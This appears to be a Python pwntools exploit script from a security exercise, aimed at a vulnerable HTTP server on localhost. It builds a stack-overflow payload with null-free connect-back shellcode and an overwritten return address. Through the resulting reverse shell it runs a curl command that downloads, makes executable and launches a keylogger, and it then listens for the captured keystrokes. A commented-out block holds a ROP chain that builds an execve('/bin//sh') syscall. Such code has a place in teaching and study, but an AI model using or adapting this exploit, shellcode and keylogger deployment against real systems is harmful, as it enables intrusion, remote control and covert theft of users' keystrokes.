#!/bin/python3
import threading
from pwn import *
import requests
from socket import *
import time
from struct import pack
from pwnlib.encoders.encoder import encode
import sys
from struct import pack
import http.server
import socketserver

# RUN AS ROOT IN ORDER TO EXPOSE THE KEYLOGGER WITH PERMISSIONS

server_addr = "localhost"
port = 8080
server_addr_ncat = '127.0.0.1'
ncat_port = 1337
# Expose the exploit so it can be curled
serve_port = 7331
directory = "."

host_keyloger = "0.0.0.0"
keylogger_port = 5000


input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
message_prefix = b"GET /data.txt HTTP/1.1\r\n" # Start of the valid HTTP request
message_prefix_len = len(message_prefix)

keylogger_cmd = f"curl {server_addr}:{serve_port}/keylogger_exec/keylogger --output keylogger && chmod +x keylogger && ./keylogger"

context.arch = 'amd64'
context.os = 'linux'

shellcode = asm(shellcraft.connect(server_addr_ncat, ncat_port) + shellcraft.dupsh())

null_free = encode(shellcode, avoid=b'\x00\x0a\x0d') 

# TODO
target_buf=0x7ffff7743dd0 - 0x250 # rbp - 0x250
target_buf+= input_buffer_prefix_len + message_prefix_len # offset from default data

# TODO
ret_addr_offset=0x250
ret_addr_offset+=0x8

# Use pwntools to set up a connection to the app running under netcat

# Wait for the server to send the greeting message

# Construct the payload
#                                                    ┌> rbp                       ┌> target_buf
#                                        |<-----------ret_addr_offset------------>|
# Stack: <HIGH ADDRESSES> ...|==retaddr==|spilled_rbp|===========buffer===========| <LOW ADDRESSES>  (stack grow direction -->)
# Required payload:          |new_retaddr|qqqqqqqqqqqqqqqqqqqqqqqqqqqqqq|shellcode|                                                                   
#                                   '----------------points to--------------------^
payload = message_prefix
payload += null_free
payload += b"q" * (ret_addr_offset - len(shellcode) - message_prefix_len - input_buffer_prefix_len) # padding bytes
# This is the return address we're writing
# We use pack("<Q") to ensure that:
#  - The return address we inject is 64 bits long (Q)
#  - We use little-endian byte ordering
payload += struct.pack("<Q", target_buf)
# We end with a line return to finish the scanf
payload += b"\r\n\r\n"

print(f"EXPLOIT: {payload}")

handler = http.server.SimpleHTTPRequestHandler
httpd = None

def server():
    global httpd
    httpd = socketserver.TCPServer(("", serve_port), handler)
    print(f"Serving {directory} at http://{server_addr}:{serve_port}")
    threading.Timer(10, httpd.shutdown).start()
    httpd.serve_forever()

t = threading.Thread(target=server)
t.start()
while httpd is None:
    time.sleep(0.1)

def listen_keys():
    with socket(AF_INET, SOCK_STREAM) as s:
        s.bind((host_keyloger, keylogger_port))
        s.listen(1)
        print(f"Listening on {host_keyloger}:{keylogger_port}...")

        conn, addr = s.accept()
        with conn:
            print(f"Connected by {addr}")
            while True:
                data = conn.recv(1024)
                print(data.decode(), end='')

t = threading.Thread(target=listen_keys)
t.start()
time.sleep(0.5)

def listen():
    with socket(AF_INET, SOCK_STREAM) as s:
        s.bind((server_addr_ncat, ncat_port))
        s.listen(1)
        print(f"Listening on {server_addr_ncat}:{ncat_port}...")

        conn, addr = s.accept()
        with conn:
            print(f"Connected by {addr}")
            
            conn.send(("echo \"START\"" + '\n').encode())
            data = conn.recv(1024)
            print(data.decode(), end='')

            conn.send((keylogger_cmd + '\n').encode())

            conn.send(("echo \"END\"" + '\n').encode())
            data = conn.recv(1024)
            print(data.decode(), end='')

            time.sleep(5)
            httpd.shutdown()
            httpd.server_close()


t = threading.Thread(target=listen)
t.start()
time.sleep(0.5)


# Send the payload
r = remote(server_addr, port)
r.send(payload)

t.join()


"""



# Build the payload
input_buffer_rbp_offset = 0x250 # The input buffer starts at original_rbp-0x250 (see disassembly)
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)

sc1_exploit = message_prefix
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - message_prefix_len
sc1_exploit += b"q" * padding_size
sc1_exploit += p
print(f"PADDING {padding_size}")
sc1_exploit += b"\r\n\r\n"

print(f"EXPLOIT: {sc1_exploit}")

with open("payload", "wb") as file:
    file.write(sc1_exploit)

### PERFORM THE ATTACK ###
sleep(2) # Let the server restart
r = remote(server_addr, port)
r.send(sc1_exploit) # Send attack payload

r.interactive() 

### CREATE THE ATTACK PAYLOAD ###
# Padding goes here
p = b''

p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403519) # pop rax ; ret
p += b'/bin//sh'
p += pack('<Q', 0x0000000000403514) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403527) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000403514) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000402801) # pop rdi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000402599) # pop rsi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403518) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403527) # xor rax, rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040352b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # syscall
"""